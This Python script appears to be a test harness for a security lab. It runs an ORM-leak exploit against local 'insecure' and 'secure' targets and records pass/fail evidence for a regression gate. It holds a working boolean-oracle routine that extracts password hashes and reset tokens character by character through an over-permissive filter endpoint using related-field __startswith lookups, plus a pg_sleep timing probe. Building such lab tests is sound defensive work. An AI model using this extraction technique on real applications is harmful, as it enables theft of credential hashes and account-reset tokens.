"""
ORM-leak exploit runner for lab02 (equivalent to lab01's exfil-replay.mjs).

Extracts two seeded flags from a TARGET through the over-permissive filter
endpoint using a boolean side-channel oracle, probes the timing oracle, and
decides whether the target leaked. Writes evidence + summary.json carrying a
fresh ISO timestamp so the M3 regression gate can reject stale evidence.

Importable with no side effects; run as a script for a single target:
    BASE_URL=http://127.0.0.1:5002 TARGET=insecure python tests/orm_oracle.py

Verdict per flag = the seeded FLAG{...} value appears in the extracted string.
leaked = flag1Leaked or flag2Leaked (the ORM-leak primitive). timingOracle is
recorded but NON-BLOCKING (timing is inherently flaky).
"""
import json
import os
import re
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

import httpx

LAB_ROOT = Path(__file__).resolve().parent.parent

# Boolean-oracle field (1-hop FK) and 2-hop FK field, confirmed from models.py:
#   Story.author -> User.password_hash          (FLAG 1)
#   Story.author -> User.secrets.reset_token    (FLAG 2, related_name="secrets")
FLAG1_FIELD = "author__password_hash"
FLAG2_FIELD = "author__secrets__reset_token"

# Exact seeded flag values — matched literally so an unrelated FLAG{...} cannot
# false-positive the verdict.
FLAG1_VALUE = "FLAG{1st_flag_orm_user_leak}"
FLAG2_VALUE = "FLAG{2nd_flag_orm_secret_leak}"

# Ordered charset: lowercase before the other users' divergence chars so the
# oracle deterministically follows alice's record (lexicographically smallest
# branch) when several records share a prefix like "$2b$12$".
CHARSET = "$.abcdefghijklmnopqrstuvwxyz0123456789_{}/ABCDEFGHIJKLMNOPQRSTUVWXYZ"

FLAG_RE = re.compile(r"FLAG\{[^}]*\}")
SEARCH_PATH = "/api/stories/search/"
TIMING_PATH = "/api/stories/search/timing/"


def _hits(client, base_url, field_lookup, value):
    """Return (status_code, hit_count). A non-200 response counts as 0 hits.
    Retries once on a transient HTTP error so a single network blip mid-extraction
    does not truncate the secret and produce a spurious 'no leak' on the victim."""
    params = {"filter_field": field_lookup, "filter_value": value}
    for attempt in range(2):
        try:
            response = client.get(base_url + SEARCH_PATH, params=params)
        except httpx.HTTPError as error:
            if attempt == 0:
                time.sleep(0.2)
                continue
            return 0, f"__http_error__: {error}"
        if response.status_code != 200:
            return response.status_code, 0
        try:
            return 200, len(response.json())
        except ValueError:
            return response.status_code, 0


def extract_secret(client, base_url, field, max_len=80):
    """Boolean-oracle char-by-char extraction, bounded and flag-terminated."""
    lookup = f"{field}__startswith"
    result = ""
    for _ in range(max_len):
        advanced = False
        for candidate in CHARSET:
            status, count = _hits(client, base_url, lookup, result + candidate)
            if isinstance(count, int) and count > 0:
                result += candidate
                advanced = True
                break
        if not advanced:
            break
        if FLAG_RE.search(result):  # got a complete FLAG{...}; stop early
            break
    return result


def probe_field_blocked(client, base_url, field):
    """True when the target refuses the sensitive field (secure returns 403)."""
    status, _ = _hits(client, base_url, f"{field}__startswith", "x")
    return status == 403


def probe_timing(client, base_url):
    """Measure the timing oracle: a matching filter triggers pg_sleep on victim."""

    def latency(value):
        start = time.monotonic()
        try:
            client.get(
                base_url + TIMING_PATH,
                params={"filter_field": f"{FLAG1_FIELD}__startswith", "filter_value": value},
            )
        except httpx.HTTPError:
            pass
        return time.monotonic() - start

    t_hit = latency("$")       # matches all hashes -> pg_sleep(0.5) on victim
    t_miss = latency("ZZZZZ")  # matches nothing -> no sleep
    return {"t_hit": round(t_hit, 3), "t_miss": round(t_miss, 3), "delta": round(t_hit - t_miss, 3)}


def run_target(base_url, target, evidence_dir):
    expected_leak = target == "insecure"
    out_dir = LAB_ROOT / evidence_dir
    out_dir.mkdir(parents=True, exist_ok=True)

    with httpx.Client(timeout=15) as client:
        # Probe the whitelist FIRST, before the many-request extraction burns the
        # defense's rate-limit budget (else a 429 would mask the real 403).
        field_blocked = probe_field_blocked(client, base_url, FLAG1_FIELD)
        flag1 = extract_secret(client, base_url, FLAG1_FIELD)
        flag2 = extract_secret(client, base_url, FLAG2_FIELD)
        timing = probe_timing(client, base_url)

    flag1_leaked = FLAG1_VALUE in flag1
    flag2_leaked = FLAG2_VALUE in flag2
    timing_oracle = timing["delta"] > 0.3  # non-blocking evidence only
    leaked = flag1_leaked or flag2_leaked
    match = leaked == expected_leak

    (out_dir / "flag1.txt").write_text(f"field={FLAG1_FIELD}\nextracted={flag1!r}\nleaked={flag1_leaked}\n")
    (out_dir / "flag2.txt").write_text(f"field={FLAG2_FIELD}\nextracted={flag2!r}\nleaked={flag2_leaked}\n")
    (out_dir / "timing.json").write_text(json.dumps(timing, indent=2) + "\n")

    summary = {
        "target": target,
        "baseUrl": base_url,
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "verdicts": {
            "flag1Leaked": flag1_leaked,
            "flag2Leaked": flag2_leaked,
            "fieldBlocked": field_blocked,
            "timingOracle": timing_oracle,
        },
        "leaked": leaked,
        "expectedLeak": expected_leak,
        "match": match,
    }
    (out_dir / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    return summary


def main():
    base_url = os.environ.get("BASE_URL", "http://127.0.0.1:5002").rstrip("/")
    target = "secure" if os.environ.get("TARGET") == "secure" else "insecure"
    evidence_dir = os.environ.get("EVIDENCE_DIR", f"evidence/{target}")

    summary = run_target(base_url, target, evidence_dir)
    print(json.dumps(summary, indent=2))
    if not summary["match"]:
        print(f"FAIL: target={target} leaked={summary['leaked']} expected={summary['expectedLeak']}", file=sys.stderr)
        sys.exit(1)


if __name__ == "__main__":
    main()
